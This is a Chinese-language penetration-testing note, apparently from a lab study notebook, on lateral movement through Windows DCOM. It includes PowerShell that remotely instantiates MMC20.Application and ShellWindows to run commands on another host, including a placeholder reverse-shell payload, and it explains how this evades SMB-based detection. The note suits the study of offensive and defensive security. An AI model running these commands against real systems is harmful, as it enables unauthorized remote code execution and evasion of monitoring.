# 💥 DCOM 遠端物件呼叫橫向移動 (dcom-lateral-movement)

本文件說明利用 Windows 分散式元件物件模型 (DCOM, Distributed Component Object Model) 物件介面，在內網主機間進行遠端程式碼執行與橫向移動的原理與操作技巧。

---

## 🔍 漏洞成因與原理

**DCOM (Distributed Component Object Model)** 是微軟讓軟體元件能夠透過網路跨電腦進行通訊與呼叫的技術。DCOM 主要基於 RPC (預設使用 TCP 135 埠及動態高端連接埠) 運作。

當攻擊者取得具備目標主機本機管理員權限的使用者認證（或透過 Kerberos 認證工作階段）時，可以透過 DCOM 介面遠端實例化（Instantiate）目標系統上的特定 COM 類別。若該類別暴露了能夠啟動處理程序的方法（例如 `ExecuteShellCommand` 或 `ShellExecute`），攻擊者便能直接在目標遠端主機上執行任意指令或反彈 Shell，且往往能規避傳統基於 SMB (如 PsExec) 的端點偵測。

---

## 🛠️ 常見利用與繞過技巧

### 1. 使用 MMC20.Application 物件橫向移動
`MMC20.Application` COM 物件具備 `Document.ActiveView.ExecuteShellCommand` 方法，可直接執行遠端應用程式：
```powershell
# 1. 遠端建立 COM 物件實例
$dcom = [Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "192.168.131.73"))

# 2. 呼叫方法執行指令 (例如執行反彈 Shell 或下載 Payload)
$dcom.Document.ActiveView.ExecuteShellCommand("powershell.exe", $null, "-e <BASE64_REVERSE_SHELL>", "7")
```

### 2. 使用 ShellWindows 物件橫向移動
若目標環境對 MMC 物件進行了限制，可嘗試利用 `ShellWindows` 物件：
```powershell
# 透過 CLSID 遠端實例化 ShellWindows
$com = [Activator]::CreateInstance([type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39", "192.168.131.73"))

# 利用 Item 取得當前桌面環境並執行指令
$com.Item().Document.Application.ShellExecute("cmd.exe", "/c whoami > C:\pwned.txt", "C:\Windows\System32", $null, 0)
```

### 3. 優勢與防禦繞過
- **無須開啟特定服務**：不像 PsExec 需要上傳執行檔並動態註冊 Windows 服務（避免產生 7045 事件日誌）。
- **協定多樣性**：流量主要走 RPC / DCOM 通訊，適用於 SMB 連線受限但 RPC 開放的網路環境。

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[Windows Active Directory 橫向移動]]（在取得內網主機本機管理員存取權後，透過 PowerShell 遠端實例化 `MMC20.Application` DCOM 物件呼叫 `ExecuteShellCommand`，成功在目標主機 `files04` 上執行指令並回連 Shell）。
